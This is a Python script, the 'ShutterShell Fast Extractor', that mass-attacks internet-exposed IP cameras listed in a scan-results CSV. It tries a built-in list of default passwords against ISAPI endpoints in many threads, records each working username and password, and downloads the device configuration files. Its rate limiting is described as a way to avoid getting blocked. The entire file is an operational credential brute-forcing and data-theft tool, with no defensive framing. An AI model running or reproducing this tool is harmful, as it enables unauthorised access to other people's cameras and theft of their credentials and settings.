#!/usr/bin/env python3
"""
ShutterShell Fast Extractor
Multi-threaded config extraction with rate limiting.
"""
import csv
import os
import sys
import time
import threading
from queue import Queue
from concurrent.futures import ThreadPoolExecutor, as_completed
import requests
from requests.auth import HTTPDigestAuth
from loguru import logger

requests.packages.urllib3.disable_warnings()


class RateLimiter:
    """Simple rate limiter to avoid getting blocked."""
    def __init__(self, requests_per_second=10):
        self.interval = 1.0 / requests_per_second
        self.lock = threading.Lock()
        self.last_request = 0

    def wait(self):
        with self.lock:
            now = time.time()
            elapsed = now - self.last_request
            if elapsed < self.interval:
                time.sleep(self.interval - elapsed)
            self.last_request = time.time()


def extract_single(target, rate_limiter, timeout=5):
    """Extract config from a single target."""
    ip, port = target
    result = {'ip': ip, 'port': port, 'status': 'failed', 'username': '', 'password': '', 'config': None}

    credentials = [
        ('admin', 'admin123'), ('admin', 'Admin123'), ('admin', 'admin'),
        ('admin', 'Fst1234+'), ('admin', '123456'), ('admin', 'password'),
        ('root', 'root'), ('root', 'root123'), ('test', 'test'),
    ]

    session = requests.Session()
    session.headers.update({'User-Agent': 'Mozilla/5.0'})

    for user, password in credentials:
        rate_limiter.wait()
        try:
            auth = HTTPDigestAuth(user, password)
            url = f'http://{ip}:{port}/ISAPI/Security/users'
            r = session.get(url, auth=auth, timeout=timeout, verify=False)

            if r.status_code == 200 and 'userName' in r.text:
                result['username'] = user
                result['password'] = password
                result['status'] = 'authenticated'

                # Try to get config
                rate_limiter.wait()
                config_url = f'http://{ip}:{port}/ISAPI/System/configurationFile'
                r2 = session.get(config_url, auth=auth, timeout=timeout * 2, verify=False)
                if r2.status_code == 200 and len(r2.content) > 100:
                    result['config'] = r2.content
                    result['status'] = 'config_downloaded'
                break
        except:
            pass

    return result


def fast_extract(input_csv, output_dir, workers=20, timeout=5, rps=50):
    """Fast multi-threaded extraction."""
    os.makedirs(output_dir, exist_ok=True)
    configs_dir = os.path.join(output_dir, 'configs')
    os.makedirs(configs_dir, exist_ok=True)

    # Read targets
    targets = []
    with open(input_csv, 'r') as f:
        reader = csv.reader(f)
        for row in reader:
            if len(row) >= 6:
                ip, port = row[0], row[1]
                vul = row[5] if len(row) > 5 else ''
                if 'config-leak' in vul or 'cve-2017-7921' in vul or 'weak-password' in vul:
                    targets.append((ip, port))
    targets = list(set(targets))

    print(f"\n{'='*60}")
    print(f"  ShutterShell Fast Extractor")
    print(f"{'='*60}")
    print(f"  Targets: {len(targets)}")
    print(f"  Workers: {workers}")
    print(f"  Rate: {rps} req/s")
    print(f"  Timeout: {timeout}s")
    print(f"{'='*60}\n")

    # Initialize CSV
    csv_path = os.path.join(output_dir, 'extracted.csv')
    with open(csv_path, 'w', newline='') as f:
        writer = csv.writer(f)
        writer.writerow(['ip', 'port', 'status', 'username', 'password'])

    rate_limiter = RateLimiter(rps)
    results = []
    success = 0
    failed = 0

    start_time = time.time()

    with ThreadPoolExecutor(max_workers=workers) as executor:
        futures = {executor.submit(extract_single, t, rate_limiter, timeout): t for t in targets}

        for i, future in enumerate(as_completed(futures), 1):
            result = future.result()
            results.append(result)

            # Save config if downloaded
            if result['config']:
                filename = f"{result['ip']}-{result['port']}-config.bin"
                filepath = os.path.join(configs_dir, filename)
                with open(filepath, 'wb') as f:
                    f.write(result['config'])

            # Append to CSV
            with open(csv_path, 'a', newline='') as f:
                writer = csv.writer(f)
                writer.writerow([result['ip'], result['port'], result['status'],
                               result['username'], result['password']])

            if result['status'] in ['authenticated', 'config_downloaded']:
                success += 1
                print(f"[{i}/{len(targets)}] ✓ {result['ip']}:{result['port']} → {result['username']}:{result['password']}")
            else:
                failed += 1

            # Progress
            if i % 10 == 0:
                elapsed = time.time() - start_time
                rate = i / elapsed if elapsed > 0 else 0
                print(f"  Progress: {i}/{len(targets)} | Success: {success} | Failed: {failed} | Rate: {rate:.1f}/s")

    elapsed = time.time() - start_time

    print(f"\n{'='*60}")
    print(f"  EXTRACTION COMPLETE")
    print(f"{'='*60}")
    print(f"  Total targets: {len(targets)}")
    print(f"  Successful: {success}")
    print(f"  Failed: {failed}")
    print(f"  Time: {elapsed:.1f}s")
    print(f"  Rate: {len(targets)/elapsed:.1f} targets/s")
    print(f"  Results: {output_dir}/")
    print(f"{'='*60}\n")

    return results


if __name__ == '__main__':
    import argparse

    parser = argparse.ArgumentParser(description='ShutterShell Fast Extractor')
    parser.add_argument('-i', '--input', required=True, help='Input results.csv')
    parser.add_argument('-o', '--output', default='fast_extracted', help='Output directory')
    parser.add_argument('-w', '--workers', type=int, default=20, help='Worker threads')
    parser.add_argument('-t', '--timeout', type=int, default=5, help='Request timeout')
    parser.add_argument('--rps', type=int, default=50, help='Requests per second')

    args = parser.parse_args()
    fast_extract(args.input, args.output, args.workers, args.timeout, args.rps)
